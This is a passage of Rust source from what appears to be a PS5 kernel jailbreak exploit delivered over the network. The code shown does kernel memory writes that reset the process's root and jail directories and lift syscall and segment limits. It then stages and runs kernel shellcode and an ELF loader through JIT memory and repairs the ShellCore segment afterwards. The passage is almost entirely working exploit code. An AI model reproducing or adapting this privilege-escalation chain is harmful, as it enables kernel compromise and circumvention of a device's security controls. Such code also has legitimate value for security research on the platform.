            (fd_ptr + ro.filedesc.rdir, (rootvnode & 0xFFFFFFFF) as u32),
            (fd_ptr + ro.filedesc.rdir + 4, ((rootvnode >> 32) & 0xFFFFFFFF) as u32),
            (fd_ptr + ro.filedesc.jdir, 0),
            (fd_ptr + ro.filedesc.jdir + 4, 0),
        ];
        self.kwrite32_batch_rw(&fd_writes);
        info!("Filesystem roots set");

        let dynlib_writes: Vec<(u64, u32)> = vec![
            (dynlib + dl.syscall_start, 0),
            (dynlib + dl.syscall_start + 4, 0),
            (dynlib + dl.syscall_end, 0xFFFFFFFF),
            (dynlib + dl.syscall_end + 4, 0xFFFFFFFF),
            (dynlib + dl.status, 0),
        ];
        self.kwrite32_batch_rw(&dynlib_writes);

        let seg_writes: Vec<(u64, u32)> = vec![
            (eboot_segs + dl.seg_addr, 0),
            (eboot_segs + dl.seg_addr + 4, 0),
            (eboot_segs + dl.seg_size, 0xFFFFFFFF),
            (eboot_segs + dl.seg_size + 4, 0xFFFFFFFF),
        ];
        self.kwrite32_batch_rw(&seg_writes);
        info!("Dynlib + eboot patched");
        info!("Privilege escalation complete!");
        phase!("priv_esc");

        // ── Post-escalation mega shellcode ──
        let allproc_addr = self.stages.kbase + self.ko.allproc;
        let lk = self.stages.fw.lk;
        let sn = self.stages.fw.sn;

        info!("Loading shellcode + binaries...");
        let post_esc_entry_off = 0x1C0u64;

        let sc_pages = PAGE_SIZE;
        let chain = self.stages.stage_jitshm_create(sc_pages);
        self.send_chain(&chain, None);
        let sc_fd_data = recv_exact(&mut self.conn, 8, 45);
        let sc_fd = i64::from_le_bytes(sc_fd_data[..8].try_into().unwrap_or([0; 8]));
        if sc_fd < 0 {
            let chain = self.stages.stage_done("POST_ESC JITSHM FAIL", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }

        let chain = self.stages.stage_mmap_fd(sc_pages, sc_fd as u64, 7, 1);
        self.send_chain(&chain, None);
        let sc_base = u64_at(&recv_exact(&mut self.conn, 8, 45), 0);
        if sc_base == 0 || sc_base == 0xFFFFFFFFFFFFFFFF {
            let chain = self.stages.stage_done("POST_ESC MMAP FAIL", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }

        let sc_padded = pad16(post_esc_bin.len()) as u64;
        let chain = self.stages.stage_recv_into(sc_base, sc_padded);
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(5));
        let mut sc_buf = post_esc_bin.clone();
        sc_buf.resize(sc_padded as usize, 0);
        self.conn.write_all(&sc_buf)?;
        recv_exact(&mut self.conn, 4, 45);

        let kexp_pages = ((kexp_bin.len() as u64 + PAGE_SIZE - 1) & !(PAGE_SIZE - 1)) as u64;
        let elfldr_pages = ((elfldr_bin.len() as u64 + PAGE_SIZE - 1) & !(PAGE_SIZE - 1)) as u64;
        let staging_total = kexp_pages + elfldr_pages;
        let chain = self.stages.stage_mmap_fd(staging_total, 0xFFFFFFFF, 3, 0x1002);
        self.send_chain(&chain, None);
        let kexp_staging = u64_at(&recv_exact(&mut self.conn, 8, 45), 0);
        let elfldr_staging = kexp_staging + kexp_pages;

        let chain = self.stages.stage_recv_into(kexp_staging, staging_total);
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(5));
        let mut staging_blob = kexp_bin.clone();
        staging_blob.resize(kexp_pages as usize, 0);
        let mut elfldr_padded = elfldr_bin.clone();
        elfldr_padded.resize(elfldr_pages as usize, 0);
        staging_blob.extend(elfldr_padded);
        self.conn.write_all(&staging_blob)?;
        recv_exact(&mut self.conn, 4, 45);
        info!(
            sc = format_args!("0x{sc_base:x}"),
            staging = format_args!("0x{kexp_staging:x}"),
            total = format_args!("0x{staging_total:x}"),
            "Binaries loaded"
        );
        phase!("load_binaries");

        // Resolve numeric MIBs
        let oid_b_kind = self.stages.kbase + ro.oid_b.kind;
        let oid_b_arg1 = self.stages.kbase + ro.oid_b.arg1;
        let oid_a_kind = self.stages.kbase + ro.oid_a.kind;
        let oid_a_arg1 = self.stages.kbase + ro.oid_a.arg1;
        let cpus_oid = self.stages.kbase + ro.oid_a.kind - 0x1C;
        let maxcpus_oid = self.stages.kbase + ro.oid_b.kind - 0x1C;

        let mib_vals = self.kread32_batch(&[
            cpus_oid + 0x18,
            maxcpus_oid + 0x18,
            cpus_oid + 0x08,
            cpus_oid + 0x0C,
        ]);
        let cpus_num = mib_vals[0] as i32;
        let maxcpus_num = mib_vals[1] as i32;
        let smp_oid = (mib_vals[2] as u64) | ((mib_vals[3] as u64) << 32);
        let smp_num = self.kread32_batch(&[smp_oid + 0x18])[0] as i32;

        let mib_cpus = [1i32, smp_num, cpus_num, 0];
        let mib_maxcpus = [1i32, smp_num, maxcpus_num, 0];
        let mib_oidc = &ro.oid_c.mib;
        let mib_oidc_len = mib_oidc.len() as u32;

        let s = self.stages.scratch;
        let args_addr = s + 0x0300;

        // Pack mega2 args struct
        let mut args: Vec<u8> = Vec::new();
        args.extend_from_slice(&(self.stages.lk + lk.sysctl).to_le_bytes());
        args.extend_from_slice(&(self.stages.lk + lk.pipe2).to_le_bytes());
        args.extend_from_slice(&(self.stages.lk + lk.close).to_le_bytes());
        args.extend_from_slice(&(self.stages.lk + lk.aio_multi_cancel.unwrap_or(0)).to_le_bytes());
        for &v in &mib_cpus { args.extend_from_slice(&v.to_le_bytes()); }
        for &v in &mib_maxcpus { args.extend_from_slice(&v.to_le_bytes()); }
        let mut oidc_padded_mib = mib_oidc.clone();
        oidc_padded_mib.resize(4, 0);
        for &v in &oidc_padded_mib { args.extend_from_slice(&v.to_le_bytes()); }
        args.extend_from_slice(&3u32.to_le_bytes());
        args.extend_from_slice(&3u32.to_le_bytes());
        args.extend_from_slice(&mib_oidc_len.to_le_bytes());
        args.extend_from_slice(&0u32.to_le_bytes());
        args.extend_from_slice(&fd_ptr.to_le_bytes());
        args.extend_from_slice(&found_proc.to_le_bytes());
        args.extend_from_slice(&(ro.proc_aio_info as u32).to_le_bytes());
        args.extend_from_slice(&(ro.aio_group.waiters as u32).to_le_bytes());
        args.extend_from_slice(&ro.oid_original_kind.to_le_bytes());
        args.extend_from_slice(&0u32.to_le_bytes());
        args.extend_from_slice(&oid_c_kind_addr.to_le_bytes());
        args.extend_from_slice(&oid_c_arg1_addr.to_le_bytes());
        args.extend_from_slice(&saved_oid_c_arg1[0].to_le_bytes());
        args.extend_from_slice(&saved_oid_c_arg1[1].to_le_bytes());
        args.extend_from_slice(&oid_b_kind.to_le_bytes());
        args.extend_from_slice(&oid_b_arg1.to_le_bytes());
        args.extend_from_slice(&saved_oid_b_arg1[0].to_le_bytes());
        args.extend_from_slice(&saved_oid_b_arg1[1].to_le_bytes());
        args.extend_from_slice(&oid_a_kind.to_le_bytes());
        args.extend_from_slice(&oid_a_arg1.to_le_bytes());
        args.extend_from_slice(&saved_oid_a_arg1[0].to_le_bytes());
        args.extend_from_slice(&saved_oid_a_arg1[1].to_le_bytes());
        args.extend_from_slice(&(cleanup_ids.len() as u32).to_le_bytes());
        args.extend_from_slice(&(valid_aio_fds.len() as u32).to_le_bytes());
        args.extend_from_slice(&(self.stages.lk + lk.jitshm_create.unwrap_or(0)).to_le_bytes());
        args.extend_from_slice(&(self.stages.lk + lk.mmap).to_le_bytes());
        args.extend_from_slice(&(self.stages.n + sn.plt_pthread_create).to_le_bytes());
        args.extend_from_slice(&(self.stages.n + sn.plt_pthread_join).to_le_bytes());
        args.extend_from_slice(&(self.stages.n + sn.plt_memcpy).to_le_bytes());
        args.extend_from_slice(&allproc_addr.to_le_bytes());
        args.extend_from_slice(&kexp_staging.to_le_bytes());
        args.extend_from_slice(&(kexp_bin.len() as u32).to_le_bytes());
        args.extend_from_slice(&(elfldr_bin.len() as u32).to_le_bytes());
        args.extend_from_slice(&elfldr_staging.to_le_bytes());
        args.extend_from_slice(&ucred.to_le_bytes());
        for &v in &orig_ucred { args.extend_from_slice(&v.to_le_bytes()); }
        args.extend_from_slice(&[0u8; 12]);
        for &cid in &cleanup_ids { args.extend_from_slice(&cid.to_le_bytes()); }
        for &fd in &valid_aio_fds { args.extend_from_slice(&fd.to_le_bytes()); }
        args.extend_from_slice(&[0u8; 0x38]);

        let args_padded = pad16(args.len()) as u64;
        let chain = self.stages.stage_recv_into(args_addr, args_padded);
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(2));
        let mut args_buf = args.clone();
        args_buf.resize(args_padded as usize, 0);
        self.conn.write_all(&args_buf)?;
        recv_exact(&mut self.conn, 4, 45);

        let sc_stack = 0x10000u64;
        let chain = self.stages.stage_mmap_fd(sc_stack, 0xFFFFFFFF, 3, 0x1002);
        self.send_chain(&chain, None);
        let sc_stack_top = u64_at(&recv_exact(&mut self.conn, 8, 45), 0) + sc_stack;

        let result_abs_off = 0x160u64 + cleanup_ids.len() as u64 * 4 + valid_aio_fds.len() as u64 * 4;
        phase!("send_args");

        info!("Running mega shellcode...");
        let chain = self.stages.stage_call_shellcode(
            sc_base + post_esc_entry_off,
            args_addr,
            result_abs_off,
            0x38,
            sc_stack_top,
        );
        self.send_chain(&chain, None);
        let result_data = recv_exact(&mut self.conn, 0x38, 120);

        let master_rd = i32_at(&result_data, 0x00);
        let master_wr = i32_at(&result_data, 0x04);
        let victim_rd = i32_at(&result_data, 0x08);
        let victim_wr = i32_at(&result_data, 0x0C);
        let _sc_mfd = u64_at(&result_data, 0x10);
        let _sc_vfd = u64_at(&result_data, 0x18);
        let sc_zeroed = i32_at(&result_data, 0x20);
        let sc_aio_rv = i32_at(&result_data, 0x24);
        let sc_closed = i32_at(&result_data, 0x28);
        let sc_kexp_rv = i32_at(&result_data, 0x2C);
        let sc_status = i32_at(&result_data, 0x30);

        info!("pipes: master=[{master_rd},{master_wr}] victim=[{victim_rd},{victim_wr}]");
        info!(zeroed = sc_zeroed, total = cleanup_ids.len(), "waiters");
        info!(aio_rv = sc_aio_rv, closed = sc_closed, kexp_rv = sc_kexp_rv);
        phase!("mega_shellcode");

        if sc_status != 0 {
            let chain = self.stages.stage_done(
                &format!("MEGA SHELLCODE FAIL status={sc_status}"),
                true,
            );
            self.send_chain(&chain, None);
            return Ok(false);
        }

        // ── Post-return repair ──
        let repair_code_len = pad16(repair_bin.len()) as u64;
        let chain = self.stages.stage_recv_into(
            sc_base + POST_RETURN_REPAIR_OFFSET,
            repair_code_len,
        );
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(2));
        let mut repair_padded = repair_bin.clone();
        repair_padded.resize(repair_code_len as usize, 0);
        self.conn.write_all(&repair_padded)?;
        recv_exact(&mut self.conn, 4, 45);

        let repair_args = pack_post_return_repair_args(
            self.stages.lk + lk.read,
            self.stages.lk + lk.write,
            [master_rd, master_wr, victim_rd, victim_wr],
            eboot_segs + dl.seg_addr,
            orig_seg_addr,
            eboot_segs + dl.seg_size,
            orig_seg_size,
        );
        let repair_args_padded = pad16(repair_args.len()) as u64;
        let chain = self.stages.stage_recv_into(args_addr, repair_args_padded);
        self.send_chain(&chain, None);
        std::thread::sleep(Duration::from_millis(2));
        let mut repair_args_buf = repair_args;
        repair_args_buf.resize(repair_args_padded as usize, 0);
        self.conn.write_all(&repair_args_buf)?;
        recv_exact(&mut self.conn, 4, 45);

        info!("Restoring ShellCore segment via crossed pipes...");
        let chain = self.stages.stage_call_shellcode(
            sc_base + POST_RETURN_REPAIR_OFFSET,
            args_addr,
            0x40,
            0x18,
            sc_stack_top,
        );
        self.send_chain(&chain, None);
        let repair_result = recv_exact(&mut self.conn, 0x18, 30);
        if repair_result.len() != 0x18 {
            bail!("post-return segment repair did not respond");
        }
        let repair_status = i32_at(&repair_result, 0);
        let repair_step = u32_at(&repair_result, 4);
        let after_addr = u64_at(&repair_result, 8);
        let after_size = u64_at(&repair_result, 16);
        info!(
            status = repair_status,
            step = repair_step,
            addr = format_args!("0x{after_addr:x}"),
            size = format_args!("0x{after_size:x}"),
            "Repair result"
        );

        if repair_status != 0 || after_addr != orig_seg_addr || after_size != orig_seg_size {
            let chain = self.stages.stage_done("SHELLCORE SEGMENT RESTORE FAILED", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }

        // ── Done ──
        let chain = self.stages.stage_done(
            &format!("JAILBREAK OK kbase=0x{:x}", self.stages.kbase),
            false,
        );
        self.send_chain(&chain, None);
        let ack = recv_exact(&mut self.conn, 4, 10);
        if ack == b"DONE" {
            info!("PS5 acknowledged thread exit");
        }
        let _ = self.conn.shutdown(std::net::Shutdown::Both);

        let total_elapsed = t0.elapsed().as_secs_f64();
        info!(
            elapsed = format_args!("{total_elapsed:.1}s"),
            "RELAPSE: DONE — DHCPv6 thread exited, TCP closed"
        );
        info!("elfldr payload server should be on port 9021");

        Ok(true)
    }
}
